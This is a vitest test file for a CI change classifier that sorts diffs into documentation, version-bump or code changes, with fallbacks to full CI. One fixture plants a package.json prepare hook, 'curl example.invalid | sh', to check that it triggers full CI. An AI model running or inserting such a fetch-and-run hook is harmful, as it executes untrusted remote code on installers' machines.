import { describe, expect, it } from 'vitest';
// @ts-expect-error plain script with JSDoc types
import { classifyChanges } from '../scripts/ci/classify-changes.mjs';

// scripts/ci/classify-changes.mjs decides how much of CI a change needs.
// A wrong answer here must only ever run more of CI, never less.
const pkg = (overrides: Record<string, unknown> = {}) =>
  JSON.stringify({ name: '@fission-ai/openspec', version: '2.3.0', dependencies: { yaml: '^2.0.0' }, ...overrides });

const M = (path: string) => ({ status: 'M', path });
const A = (path: string) => ({ status: 'A', path });
const D = (path: string) => ({ status: 'D', path });

describe('classifyChanges', () => {
  describe('documentation', () => {
    it('recognizes the documentation folders and root Markdown files', () => {
      const files = [M('docs/cli.md'), A('docs-lab/guides/stores.md'), M('website/src/app.tsx'), A('assets/logo.png'), M('README.md')];
      expect(classifyChanges(files).kind).toBe('docs');
    });

    it.each([
      'src/cli/index.ts',
      'schemas/spec-driven/templates/proposal.md',
      'skills/openspec/SKILL.md',
      '.changeset/new-feature.md',
      'package.json',
      '.github/workflows/ci.yml',
      'scripts/ci/classify-changes.mjs',
      'test/fixtures/readme.md',
    ])('runs everything when %s changes alongside documentation', (path) => {
      expect(classifyChanges([M('docs/cli.md'), M(path)], pkg(), pkg()).kind).toBe('code');
    });
  });

  describe('the Version Packages pull request', () => {
    const versionFiles = [M('package.json'), M('CHANGELOG.md'), D('.changeset/add-presets.md'), D('.changeset/fix-archive.md')];

    it('recognizes a version bump, the changelog and consumed changesets', () => {
      expect(classifyChanges(versionFiles, pkg(), pkg({ version: '2.4.0' })).kind).toBe('version');
    });

    it.each([undefined, null, 4, 'invalid', '2.04.0', '2.4', '2.4.0-beta.1', '2.2.9'])(
      'requires a stable version increase, rejecting %j',
      (version) => {
        expect(classifyChanges(versionFiles, pkg(), pkg({ version })).kind).toBe('code');
      }
    );

    it('runs everything when package.json changes anything besides the version', () => {
      const head = pkg({ version: '2.4.0', dependencies: { yaml: '^3.0.0' } });
      expect(classifyChanges(versionFiles, pkg(), head).kind).toBe('code');
      const scripts = pkg({ version: '2.4.0', scripts: { prepare: 'curl example.invalid | sh' } });
      expect(classifyChanges(versionFiles, pkg(), scripts).kind).toBe('code');
    });

    it.each([
      ['only package.json changes', [M('package.json')]],
      ['the changelog is missing', [M('package.json'), D('.changeset/update.md')]],
      ['no changeset is consumed', [M('package.json'), M('CHANGELOG.md')]],
      ['another file changes too', [...versionFiles, M('src/cli/index.ts')]],
      ['a changeset is added, not consumed', [...versionFiles, A('.changeset/new.md')]],
      ['a changeset is edited', [...versionFiles, M('.changeset/other.md')]],
      ['the changeset README is deleted', [...versionFiles, D('.changeset/README.md')]],
      ['the changelog is deleted', [M('package.json'), D('CHANGELOG.md')]],
      ['a nested file is named like a changeset', [...versionFiles, D('.changeset/nested/x.md')]],
    ])('runs everything when %s', (_name, files) => {
      expect(classifyChanges(files, pkg(), pkg({ version: '2.4.0' })).kind).toBe('code');
    });

    it('runs everything when package.json cannot be read or parsed', () => {
      expect(classifyChanges(versionFiles, undefined, pkg({ version: '2.4.0' })).kind).toBe('code');
      expect(classifyChanges(versionFiles, pkg(), '{ not json').kind).toBe('code');
    });

    it('runs everything when the version did not change', () => {
      expect(classifyChanges(versionFiles, pkg(), pkg()).kind).toBe('code');
    });
  });

  it('runs everything when nothing changed', () => {
    expect(classifyChanges([]).kind).toBe('code');
  });

  describe('Nix validation', () => {
    it.each(['flake.nix', 'flake.lock', 'package.json', 'pnpm-lock.yaml', 'pnpm-workspace.yaml', 'src/core/completions/zsh.ts'])(
      'is needed when %s changes',
      (path) => {
        expect(classifyChanges([M(path)], pkg(), pkg()).nix).toBe(true);
      }
    );

    it('is not needed for other source or documentation changes', () => {
      expect(classifyChanges([M('src/core/archive.ts'), M('docs/cli.md')]).nix).toBe(false);
    });
  });
});
